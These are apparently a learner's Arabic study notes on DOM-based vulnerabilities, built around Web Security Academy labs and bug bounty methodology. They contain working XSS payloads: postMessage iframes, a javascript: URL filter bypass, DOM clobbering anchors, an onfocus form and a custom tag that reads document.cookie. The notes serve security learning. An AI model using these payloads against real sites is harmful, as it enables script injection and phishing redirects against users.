# DOM-based Vulnerabilities — Complete Notes

## 1. ما هي DOM-based vulnerabilities؟

هي ثغرات تحدث عندما تستخدم JavaScript في المتصفح بيانات غير موثوقة بطريقة غير آمنة، فتؤثر على DOM أو تنفّذ JavaScript أو تغيّر سلوك الصفحة.

الفرق الأساسي:

- Reflected XSS: البيانات تأتي من الطلب، ويعيد الخادم تضمينها في الاستجابة بطريقة خطرة.
- Stored XSS: البيانات تُحفظ على الخادم ثم تُعرض بطريقة خطرة.
- DOM-based XSS: المشكلة الأساسية في JavaScript الذي يعمل داخل المتصفح، حيث ينقل البيانات إلى مكان غير آمن.

قد تكون البيانات قادمة من URL أو Hash أو Cookie أو Web Message أو عناصر HTML.

## 2. أهم المفاهيم: Sources وSinks

### Sources — مصادر البيانات

هي الأماكن التي تستقبل منها JavaScript البيانات.

أمثلة مهمة:

```javascript
location.search
location.hash
location.href
document.referrer
document.cookie
window.name
event.data
```

### Sinks — أماكن استخدام البيانات

هي الأماكن التي قد تسبب سلوكاً خطراً عندما تصلها بيانات غير موثوقة.

أمثلة:

```javascript
element.innerHTML = data;
element.outerHTML = data;
document.write(data);
location.href = data;
element.src = data;
eval(data);
setTimeout(data);
```

ليس كل استخدام لهذه الخصائص ثغرة تلقائياً. يجب أن تفهم طبيعة البيانات وكيفية التحقق منها، وهل يستطيع المهاجم التحكم بها.

### طريقة تحليل أي DOM vulnerability

1. حدد مصدر البيانات Source.
2. اعرف هل يستطيع المستخدم التحكم في هذه البيانات.
3. تتبع انتقالها داخل JavaScript.
4. حدد الـ Sink الذي تستعمل فيه.
5. افحص عمليات التحقق أو الترميز أو التنقية.
6. اختبر في سياق المختبر أو ضمن نطاق مصرح به.
7. أثبت التأثير الفعلي، وليس مجرد ظهور النص في الصفحة.

---

# 3. مختبرات DOM XSS

## Lab 1 — DOM XSS using web messages

**الفكرة:** الموقع يستقبل رسالة من نافذة أخرى باستخدام `postMessage`، ثم يضع محتواها مباشرة داخل HTML.

الكود الضعيف:

```javascript
window.addEventListener('message', function(e) {
    document.getElementById('ads').innerHTML = e.data;
});
```

التحليل:

- Source: `e.data`
- Sink: `innerHTML`
- المشكلة: إدخال محتوى الرسالة مباشرة في HTML دون معالجة آمنة.

Payload:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/"
onload="this.contentWindow.postMessage('<img src=1 onerror=print()>','*')">
</iframe>
```

الشرح:

1. صفحة الاستغلال تفتح صفحة المختبر داخل iframe.
2. ترسل رسالة إلى الصفحة باستخدام `postMessage`.
3. الرسالة تحتوي على عنصر صورة غير صالح.
4. عند فشل تحميل الصورة يعمل `onerror`.
5. يتم استدعاء `print()`.

**Bug Bounty:** ابحث عن:

```javascript
window.addEventListener('message', ...)
```

وافحص:
- هل يتم التحقق من `event.origin`؟
- هل يتم التحقق من نوع الرسالة؟
- هل تصل الرسالة إلى `innerHTML` أو Sink خطير آخر؟

ملاحظة: استخدام `'*'` في `targetOrigin` لا يعني وحده وجود XSS؛ يجب أن تكون هناك معالجة غير آمنة للرسالة.

---

## Lab 2 — DOM XSS using web messages and a JavaScript URL

**الفكرة:** الموقع يستقبل URL من Web Message ثم يضعه في `location.href`.

الكود الضعيف:

```javascript
window.addEventListener('message', function(e) {
    var url = e.data;

    if (url.indexOf('http:') > -1 ||
        url.indexOf('https:') > -1) {
        location.href = url;
    }
}, false);
```

التحليل:

- Source: `e.data`
- Validation: `indexOf('http:')`
- Sink: `location.href`

المشكلة أن التحقق يبحث عن وجود `http:` أو `https:` في أي مكان داخل النص، بدلاً من التأكد من البروتوكول الحقيقي للرابط.

Payload:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/"
onload="this.contentWindow.postMessage('javascript:print()//http:','*')">
</iframe>
```

الشرح:

- يبدأ الرابط بـ `javascript:`.
- يحتوي لاحقاً على `http:` لتجاوز فحص `indexOf`.
- المتصفح يتعامل مع بداية الرابط على أنها JavaScript URL.
- يتم تنفيذ `print()`.

**Bug Bounty:** لا تعتمد على فحص نصي مثل `includes()` أو `indexOf()` للتحقق من URL. يجب تحليل الرابط والتحقق من البروتوكول والوجهة المسموح بها.

---

## Lab 3 — DOM XSS using web messages and JSON.parse

**الفكرة:** الرسالة تُحوّل إلى JSON، ثم يتم استخدام خصائص الكائن في عمليات الصفحة.

الكود:

```javascript
window.addEventListener('message', function(e) {
    var iframe = document.createElement('iframe'),
        ACMEplayer = {element: iframe}, d;

    document.body.appendChild(iframe);

    try {
        d = JSON.parse(e.data);
    } catch(e) {
        return;
    }

    switch(d.type) {
        case "page-load":
            ACMEplayer.element.scrollIntoView();
            break;

        case "load-channel":
            ACMEplayer.element.src = d.url;
            break;

        case "player-height-changed":
            ACMEplayer.element.style.width = d.width + "px";
            ACMEplayer.element.style.height = d.height + "px";
            break;
    }
}, false);
```

التحليل:

- Source: `e.data`
- Parser: `JSON.parse`
- Sink: `iframe.src`
- الخاصية المهمة: `d.url`

Payload:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/"
onload='this.contentWindow.postMessage("{\"type\":\"load-channel\",\"url\":\"javascript:print()\"}","*")'>
</iframe>
```

الشرح:

1. نرسل رسالة JSON صحيحة.
2. `type` تساوي `load-channel`.
3. البرنامج يدخل إلى هذا الفرع من `switch`.
4. يضع `d.url` في `iframe.src`.
5. إذا قبل المتصفح JavaScript URL في هذا السياق، يتم تنفيذ الحمولة.

**مهم:** `JSON.parse` لا ينظف البيانات ولا يجعلها آمنة. هو فقط يحول JSON إلى JavaScript object.

**Bug Bounty:** افحص الرسائل التي تحتوي على خصائص مثل:

```json
{
  "type": "load-channel",
  "url": "..."
}
```

ثم تتبع أين تُستخدم هذه الخصائص.

---

# 4. DOM-based Open Redirection

## Lab — DOM-based open redirection

**الفكرة:** رابط العودة إلى المدونة يعتمد على قيمة `url` الموجودة في عنوان الصفحة.

الكود المستخدم في المختبر:

```javascript
var returnUrl =
    /url=https?:\/\/.+/.exec(location);

if (returnUrl)
    location.href = returnUrl[1];
else
    location.href = "/";
```

التحليل:

- Source: `location`
- Parameter: `url`
- Sink: `location.href`

المشكلة أن المهاجم يستطيع التحكم في وجهة إعادة التوجيه من خلال URL parameter.

الحل:

```text
https://YOUR-LAB-ID.web-security-academy.net/post?postId=4&url=https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/
```

الشرح:

1. نفتح صفحة المقال.
2. نضيف `url` إلى الرابط.
3. نضع عنوان Exploit Server كوجهة.
4. عند الضغط على Back to Blog تتم إعادة التوجيه إلى موقع المهاجم.

**Bug Bounty:**

ابحث عن Parameters مثل:

```text
url=
return=
redirect=
redirect_url=
next=
continue=
returnUrl=
```

اختبر هل يمكن توجيه المستخدم إلى نطاق خارجي غير موثوق.

**الأثر المحتمل:**
- Phishing.
- استغلال ثقة المستخدم في نطاق الموقع.
- تمرير المستخدم إلى صفحة تسجيل دخول مزيفة.

Open Redirect وحده لا يعني دائماً XSS أو Account Takeover. يجب إثبات الأثر الإضافي إن وجد.

---

# 5. DOM-based Cookie Manipulation

## Lab — DOM-based cookie manipulation

**الفكرة:** الصفحة الرئيسية تستخدم Cookie باسم `lastViewedProduct`، وتخزن فيه عنوان آخر منتج زاره المستخدم.

القيمة العادية:

```text
https://YOUR-LAB-ID.web-security-academy.net/product?productId=1
```

المشكلة أن الصفحة تستخدم هذه القيمة لاحقاً بطريقة تسمح بإدخال HTML/JavaScript.

Payload في Exploit Server:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/product?productId=1&'><script>print()</script>" onload="if(!window.x)this.src='https://YOUR-LAB-ID.web-security-academy.net';window.x=1;">
</iframe>
```

الشرح:

1. يفتح iframe رابط المنتج المعدّل.
2. الرابط يحتوي على HTML/JavaScript إضافي.
3. الموقع يخزن الرابط في `lastViewedProduct`.
4. بعد تحميل الرابط، يقوم `onload` بتحويل iframe إلى الصفحة الرئيسية.
5. الصفحة الرئيسية تقرأ Cookie التي تم التلاعب بها.
6. عند استخدام القيمة بطريقة غير آمنة، يتم تنفيذ `print()`.

**لماذا نحتاج إلى إعادة التوجيه؟**

لأننا نريد تخزين القيمة الضارة أولاً، ثم تحميل الصفحة التي تستخدم Cookie.

**Bug Bounty:**

افحص Cookies التي تُستخدم في JavaScript، خصوصاً عندما تحتوي على:

- URLs
- أسماء صفحات
- HTML fragments
- قيم تُعرض في DOM

وجود Cookie قابلة للتعديل من العميل ليس ثغرة وحده. الخطر يظهر عندما تستخدمها الصفحة في Sink غير آمن.

---

# 6. DOM Clobbering

## ما هو DOM Clobbering؟

هو أسلوب يستخدم فيه المهاجم عناصر HTML ذات خصائص معينة مثل `id` و`name` للتأثير على متغيرات أو خصائص JavaScript العامة.

مثال:

```javascript
let config = window.config || {
    avatar: '/default.png'
};
```

إذا استطاع المهاجم إنشاء عنصر HTML يجعل `window.config` يشير إلى عنصر أو مجموعة عناصر غير متوقعة، فقد يتغير سلوك التطبيق.

الفكرة المهمة:

**DOM Clobbering ليس XSS تلقائياً.** نحتاج إلى Gadget أو كود لاحق يستخدم القيمة التي تم التلاعب بها بطريقة خطرة.

## Lab — Exploiting DOM clobbering to enable XSS

**الفكرة:** التطبيق يحتوي على:

```javascript
let defaultAvatar =
    window.defaultAvatar || {
        avatar: '/resources/images/avatarDefault.svg'
    };
```

نريد التأثير على `window.defaultAvatar` وجعل الخاصية `avatar` تحمل قيمة ضارة.

التعليق الأول:

```html
<a id=defaultAvatar>
<a id=defaultAvatar name=avatar href="cid:&quot;onerror=alert(1)//">
```

ثم نضيف تعليقاً ثانياً يحتوي على أي نص عادي.

الشرح:

1. الرابطان يحملان نفس `id`.
2. المتصفح يجمعهما ضمن DOM collection.
3. `name=avatar` يجعل الخاصية `avatar` مرتبطة بالعنصر الثاني.
4. قيمة `href` تصبح القيمة التي يقرأها التطبيق.
5. `&quot;` يتم فك ترميزها إلى علامة اقتباس مزدوجة.
6. القيمة الناتجة تؤثر في HTML الذي ينشئه التطبيق لاحقاً.
7. عند تحميل الصفحة مجدداً وتنفيذ الكود الذي يستخدم هذه القيمة، يتم تشغيل `alert(1)`.

**لماذا نحتاج إلى تعليق ثانٍ؟**

لأن التعليق الأول يزرع عناصر HTML التي تتلاعب بالمتغير، بينما تحميل التعليق التالي يؤدي إلى استخدام القيمة المتلاعب بها في المسار الضعيف.

**ملاحظات:**
- الحل المقصود يتطلب Chrome.
- DOMPurify لا يعني أن كل استخدام للـ HTML أصبح آمناً.
- يجب دراسة البروتوكولات والسياق الذي يسمح به المنقّي.

**Bug Bounty:** ابحث عن الأنماط التالية:

```javascript
window.someVariable
window.config
window.defaultAvatar
```

خصوصاً عند استخدامها مع:

```javascript
window.someVariable || defaultObject
```

ثم تحقق هل يستطيع HTML المستخدم التحكم في هذا الاسم العام.

---

## Lab — Clobbering DOM attributes to bypass HTML filters

**الفكرة:** المختبر يستخدم HTMLJanitor لتنقية HTML، لكنه يسمح بالتلاعب بالخاصية `attributes` نفسها.

التعليق:

```html
<form id=x tabindex=0 onfocus=print()>
<input id=attributes>
```

الشرح:

1. HTMLJanitor يستخدم خاصية `attributes` لفحص خصائص العنصر.
2. عنصر `input` الذي يحمل `id=attributes` يستطيع التأثير في كيفية الوصول إلى هذه الخاصية.
3. هذا يؤدي إلى فشل الفلتر في فحص الخصائص كما هو متوقع.
4. يسمح ذلك بمرور `onfocus=print()`.

بعد نشر التعليق، نستخدم Exploit Server:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/post?postId=3" onload="setTimeout(()=>this.src=this.src+'#x',500)">
</iframe>
```

غيّر `postId` إلى رقم المقال الذي وضعت فيه التعليق.

الشرح:

1. iframe يفتح المقال.
2. ينتظر 500ms حتى يتم تحميل التعليق.
3. يضيف `#x` إلى URL.
4. المتصفح ينتقل إلى العنصر الذي يحمل `id=x`.
5. يتم التركيز على النموذج.
6. يعمل `onfocus`.
7. يتم تنفيذ `print()`.

**لماذا استعملنا tabindex؟**

لأننا نحتاج إلى جعل النموذج قابلاً للتركيز (focusable).

**لماذا استعملنا setTimeout؟**

لإعطاء الصفحة وقتاً كافياً لتحميل التعليق قبل الانتقال إلى العنصر الذي نريد التركيز عليه.

**ملاحظات:**
- الحل المقصود يتطلب Chrome.
- HTML filtering لا يضمن الأمان إذا كان من الممكن التلاعب بالخصائص التي يعتمد عليها الفلتر نفسه.

---

# 7. حالات DOM أخرى درسناها سابقاً

## A. Reflected DOM XSS — document.write

النمط:

```javascript
var store = location.search;
document.write(store);
```

المشكلة:

البيانات القادمة من Query String تصل إلى `document.write` دون معالجة آمنة.

في مختبر Stock Checker استخدمنا مدخلاً يؤدي إلى الخروج من سياق HTML الحالي وإدخال عنصر جديد:

```text
"></select><img src=1 onerror=alert(1)>
```

الدرس:

يجب معرفة سياق الإدخال أولاً. نفس الحمولة لا تعمل في كل سياق.

## B. Custom-tag XSS

الفكرة:

قد يسمح التطبيق بعناصر HTML مخصصة، لكن يمكن أن تكون بعض خصائصها خطرة.

سلسلة الاستغلال:

1. إدخال Custom Element مسموح.
2. إضافة `onfocus`.
3. استخدام `tabindex` لجعل العنصر قابلاً للتركيز.
4. إعطاء العنصر `id=x`.
5. الانتقال إلى `#x` حتى يحصل على التركيز.
6. تنفيذ معالج `onfocus`.

النمط التعليمي:

```html
<custom-tag id=x tabindex=0 onfocus=alert(document.cookie)>
```

يجب أن يكون العنصر مسموحاً به من الفلتر، وأن يتم تفعيل التركيز فعلياً.

## C. Stored DOM XSS

الفكرة:

البيانات تُحفظ أولاً، ثم تُقرأ من التطبيق وتصل إلى Sink خطير في المتصفح.

الفرق عن Reflected DOM XSS:

- Reflected: البيانات تأتي غالباً من طلب المستخدم الحالي.
- Stored DOM: البيانات تبقى محفوظة، ويصل إليها المستخدمون عند تحميل الصفحة لاحقاً.

مثال مصادر البيانات:
- تعليقات.
- أسماء المستخدمين.
- إعدادات الملف الشخصي.
- بيانات محفوظة في JSON.

لا يكفي أن تكون البيانات مخزنة؛ يجب إثبات وصولها إلى Sink غير آمن.

---

# 8. جدول سريع: كيف تكتشف كل نوع؟

| النوع | ابحث عن | المشكلة |
|---|---|---|
| Web Message XSS | `message`, `event.data` | رسالة تصل إلى Sink |
| JavaScript URL | `location.href`, `location` | السماح ببروتوكول غير آمن |
| JSON Message | `JSON.parse`, `d.url` | بيانات JSON تصل إلى Sink |
| Open Redirect | `url`, `redirect`, `next` | وجهة خارجية غير موثوقة |
| Cookie Manipulation | `document.cookie` | Cookie تصل إلى HTML/JS Sink |
| DOM Clobbering | `window.name`, `id`, `name` | HTML يؤثر في متغير عام |
| Attribute Clobbering | `attributes` | التلاعب بآلية تنقية HTML |
| document.write | `document.write` | إدخال HTML غير موثوق |
| Custom-tag XSS | `onfocus`, `tabindex` | حدث قابل للتفعيل في عنصر مسموح |
| Stored DOM XSS | بيانات مخزنة + Sink | بيانات محفوظة تُنفذ عند عرضها |

---

# 9. منهجية Bug Bounty العملية

## المرحلة الأولى: تحديد نقاط الإدخال

افحص:

- Search fields.
- URL parameters.
- URL fragments.
- Cookies.
- Comments.
- Profile fields.
- Web Messages.
- JSON data.
- عناصر HTML التي يتحكم بها المستخدم.

## المرحلة الثانية: البحث عن Sources

في ملفات JavaScript وDevTools ابحث عن:

```text
location
document.cookie
document.referrer
window.name
postMessage
event.data
```

## المرحلة الثالثة: البحث عن Sinks

ابحث عن:

```text
innerHTML
outerHTML
document.write
location.href
element.src
eval
setTimeout
```

## المرحلة الرابعة: التحقق

اسأل نفسك:

1. هل يستطيع المهاجم التحكم في القيمة؟
2. هل تصل القيمة فعلاً إلى Sink؟
3. هل توجد Validation أو Sanitization؟
4. هل يمكن تجاوز الحماية؟
5. هل التنفيذ يحدث عند زيارة الضحية أم يحتاج إلى تفاعل؟
6. هل التأثير على نفس النطاق أم على نطاق خارجي؟
7. هل التأثير XSS أم Open Redirect أم تغيير DOM فقط؟

## المرحلة الخامسة: إثبات التأثير

استخدم إثباتاً آمناً ومحدوداً مثل:

```javascript
alert(1)
```

أو:

```javascript
print()
```

ولا تجمع Cookies أو بيانات مستخدمين حقيقيين لإثبات الثغرة.

---

# 10. تقييم الخطورة والأثر

| الحالة | الأثر المحتمل |
|---|---|
| DOM XSS | تنفيذ JavaScript ضمن Origin الموقع |
| DOM Open Redirect | تحويل المستخدم إلى نطاق خارجي |
| Cookie Manipulation | تغيير سلوك الصفحة، وقد يصل إلى XSS |
| DOM Clobbering | تغيير سلوك JavaScript، وقد يقود إلى XSS |
| Attribute Clobbering | تجاوز HTML filter، وقد يسمح بتنفيذ JavaScript |
| Stored DOM XSS | التأثير على كل مستخدم يزور المحتوى المتأثر |

لا ترفع Severity لمجرد نجاح الحمولة في المختبر. في Bug Bounty قيّم:
- هل يمكن الوصول إلى الضحية؟
- هل يحتاج الأمر إلى نقرة أو تفاعل؟
- هل يتطلب حساباً؟
- هل يمكن استهداف مستخدم آخر؟
- ما صلاحيات JavaScript التي تم الحصول عليها؟
- هل توجد قيود متصفح أو Origin؟

---

# 11. Checklist قبل تقديم تقرير Bug Bounty

- [ ] تحديد Source.
- [ ] تحديد Sink.
- [ ] إثبات سيطرة المهاجم على البيانات.
- [ ] إثبات مسار انتقال البيانات.
- [ ] إثبات التنفيذ أو التأثير الفعلي.
- [ ] تحديد هل الثغرة Reflected أو Stored أو DOM-based.
- [ ] توضيح تفاعل الضحية المطلوب.
- [ ] تسجيل المتصفح والإصدار الذي نجح عليه الاختبار.
- [ ] توفير خطوات إعادة الإنتاج.
- [ ] تجنب جمع بيانات حقيقية أو التأثير على مستخدمين خارج النطاق.

## الخلاصة

أهم شيء تعلمته من هذا الفصل ليس حفظ Payloads، بل فهم السلسلة:

**Source → Data Processing → Validation → Sink → Impact**

في Bug Bounty، لا تبحث فقط عن كلمة `innerHTML` أو `location.href`. ابحث عن تدفق البيانات بالكامل، لأن الثغرات المتقدمة مثل DOM Clobbering تظهر عندما تستطيع التأثير في طريقة عمل JavaScript نفسها، وليس فقط إدخال HTML أو JavaScript مباشرة.